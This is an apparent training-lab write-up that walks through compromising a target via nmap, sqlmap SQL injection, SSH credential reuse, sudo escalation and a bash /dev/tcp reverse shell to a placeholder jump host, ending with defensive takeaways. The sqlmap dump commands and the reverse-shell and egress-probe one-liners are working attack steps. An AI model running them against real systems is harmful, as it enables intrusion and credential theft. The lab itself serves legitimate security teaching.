# Lab 03 — Web App, SQL Injection & Reverse Shell

**Goal:** gain **root access** on an internal target (`<target>`) via the jump host
(`<jump-host>`), delivered through a **reverse shell**. The path is:
web reconnaissance → SQL injection → credential reuse → privilege escalation → reverse shell.

> Placeholders only — no real IPs, accounts, or credentials on this page. Use
> `<target>`, `<jump-host>`, `<jump-host-ip>`, `<user>`, `<db-user>`, `<db-pass>`.

---

## Access model

The target sits on an internal network reachable only through the jump host.
All reconnaissance and exploitation is performed from the jump host outward.

```bash
ssh -o PasswordAuthentication=yes \
    -o KbdInteractiveAuthentication=yes \
    -o PubkeyAuthentication=no \
    -o PreferredAuthentications=password,keyboard-interactive \
    <user>@<jump-host>
```

> **Gotcha — local SSH config overrides:** a `Host *` block in `~/.ssh/config` with
> `PasswordAuthentication no` will silently suppress the password prompt for *every* host.
> Explicit `-o` flags override that block and force password/keyboard-interactive auth.

---

## 1. Port & vulnerability scan — [nmap](Tools/nmap)

```bash
nmap --script vuln -A -T4 -sT <target>
```

`--script vuln` runs vulnerability NSE scripts; `-A` enables OS/version/service detection;
`-T4` is aggressive timing; `-sT` (TCP connect scan) is used instead of `-sS` (SYN scan)
because `-sS` requires root and the jump-host account may not be in sudoers — both return
the same open ports.

Relevant findings to look for:
- **22/tcp SSH** — note the version for searchsploit
- **80/tcp HTTP** — Apache version + `http-enum` script output (exposes `/admin.php`,
  `/login.php`, `/robots.txt`, `/dir/`, `/info.php`)
- **3306/tcp MySQL** — confirms a web + database stack, which points toward SQLi

---

## 2. Search for public SSH exploits — searchsploit

```bash
searchsploit OpenSSH <version>
```

Checks the local Exploit-DB copy for ready-made exploits against the discovered SSH version.
"No Results" here means SSH is not the entry point and the web app is.

---

## 3. Directory brute force — dirb

```bash
dirb http://<target>/ -f
```

`dirb` brute-forces paths from a wordlist; `-f` fine-tunes false-positive detection.
Compare the output against the `http-enum` nmap results — they should agree on the
interesting paths.

---

## 4. robots.txt — read it, don't skip it

```bash
curl http://<target>/robots.txt
```

`robots.txt` tells crawlers what *not* to index. Developers often put the paths they want
hidden here, which is exactly what an attacker wants to know. A `Disallow:` entry for a
path like `/secretTexts` advertises the hidden directory.

---

## 5. Enumerate the hidden directory

```bash
curl http://<target>/<hidden-dir>/
```

If **directory listing** is enabled (Apache default if no `index.*` is present and
`Options -Indexes` is not set), the server renders a file browser. Browse subdirectories
and look for notes, scripts, or credential files. Notes in CTF-style labs almost always
contain a hint about the intended technique — look for keywords like "injection" or
"traversal".

---

## 6. Inspect the login page

```bash
curl -i http://<target>/login.php
```

`-i` shows HTTP headers (status code confirms existence). Read the HTML to find:
- The **form method** (POST vs GET)
- The **action URL** (where the form submits)
- The **field names** — you need these for sqlmap

---

## 7. SQL injection — [sqlmap](Tools/sqlmap)

Run in three passes: confirm injection + list databases → list tables → dump the target table.

### 7a — Enumerate databases

```bash
sqlmap -u "http://<target>/login.php" --forms --batch --dbs
```

`--forms` auto-detects and tests all form fields; `--batch` accepts all prompts non-interactively.
sqlmap will identify the vulnerable parameter and the injection type
(often **time-based blind** against MySQL — each bit of data costs a `SLEEP()` round-trip,
so expect slow extraction).

> Time-based blind injection is slow by design — sqlmap serialises each test and
> multi-threading is auto-disabled for this type. Plan for several minutes per table dump.

### 7b — List tables in the target database

```bash
sqlmap -u "http://<target>/login.php" --forms --batch \
       -D <database> --tables
```

### 7c — Dump the credentials table

```bash
sqlmap -u "http://<target>/login.php" --forms --batch \
       -D <database> -T <table> --dump
```

What to look for: **plaintext passwords** (a common misconfiguration), multiple user accounts,
and any account whose name matches the target hostname — those are the most likely to reuse
credentials on SSH.

---

## 8. SSH foothold via credential reuse

```bash
ssh <db-user>@<target>
# password: <db-pass>
```

Web-app passwords stored in plaintext and reused for OS accounts is a common weakness.
Try the account whose name matches the target host first.

See **[Concepts/Lateral-Movement](Concepts/Lateral-Movement)** — credential reuse is a
textbook lateral-movement technique.

---

## 9. Privilege escalation — sudo check

```bash
sudo -l
```

The fastest privesc check: lists what the current user may run as root.
`(ALL : ALL) ALL` means the user can run *any* command as root — no exploit needed.

```bash
sudo -i       # open a root login shell
whoami        # confirm: root
```

---

## 10. Reverse shell — [netcat](Tools/netcat) listener + bash payload

See **[Concepts/Reverse-Shell](Concepts/Reverse-Shell)** for the general mechanism.

### Setup (Terminal A — jump host, listener side)

```bash
hostname -I                    # confirm the IP the target must call back to
nc -lvnp <port>                # open the listener
```

### Payload (Terminal B — target, attacker side)

```bash
sudo bash -c 'bash -i >& /dev/tcp/<jump-host-ip>/<port> 0>&1'
```

`bash -i` = interactive; `>&` and `0>&1` redirect stdin/stdout/stderr to the TCP socket;
`sudo` ensures the connecting shell runs as root.

### Egress filtering — what to do when the port is blocked

The target's outbound traffic may be filtered. Symptoms:
- `Connection timed out` (not `Connection refused`) = firewall silently drops the packet

Diagnose:

```bash
# from the target — test whether a known-open port (e.g. 22) is reachable:
timeout 5 bash -c 'echo > /dev/tcp/<jump-host-ip>/22' && echo OPEN || echo BLOCKED
```

Then probe candidate listener ports the same way until one shows `OPEN`. Move the `nc`
listener to that port and re-fire the payload. **Port 8080** is a common fallback that
egress policies leave open.

### Verify root in the caught shell

```bash
id
# expected: uid=0(root) gid=0(root) groups=0(root)
```

> The reverse shell has no TTY (Ctrl-C kills it, no tab-completion). Upgrade with:
> `python3 -c 'import pty; pty.spawn("/bin/bash")'`

---

## Takeaways

- **Directory listing enabled** — Apache serves a file browser when there is no index file
  and `Options -Indexes` is absent. Sensitive files become trivially discoverable.
- **robots.txt is a roadmap for attackers** — `Disallow` entries advertise hidden paths.
- **Time-based blind SQLi** — even with no visible output from the database, an injectable
  parameter can be fully exploited via response-timing differences. sqlmap automates this.
- **Plaintext password storage** — hashing passwords (bcrypt, argon2) limits the blast
  radius of a database dump; plaintext storage makes it a game-over.
- **Credential reuse** — the same password across the web app and OS login is a systemic
  weakness; a single dump can unlock every service.
- **Over-permissive sudoers** — `(ALL : ALL) ALL` is equivalent to giving the account root
  from the start. Principle of Least Privilege means users should only be able to sudo
  the specific commands they need.
- **Egress filtering** — outbound firewall rules can block reverse-shell ports; probe before
  assuming a port works, and prefer well-known ports (80, 443, 8080) that policies often
  leave open.

## See also

- **[Tools/nmap](Tools/nmap)** · **[Tools/netcat](Tools/netcat)** · **[Tools/ssh](Tools/ssh)**
- **[Concepts/Reverse-Shell](Concepts/Reverse-Shell)**
- **[Concepts/Lateral-Movement](Concepts/Lateral-Movement)**
- **[Concepts/Jump-Host](Concepts/Jump-Host)**
- **[Getting Started/Safety & Ethics](Getting-Started/Safety-and-Ethics)** — only test hosts
  you are authorised to test.
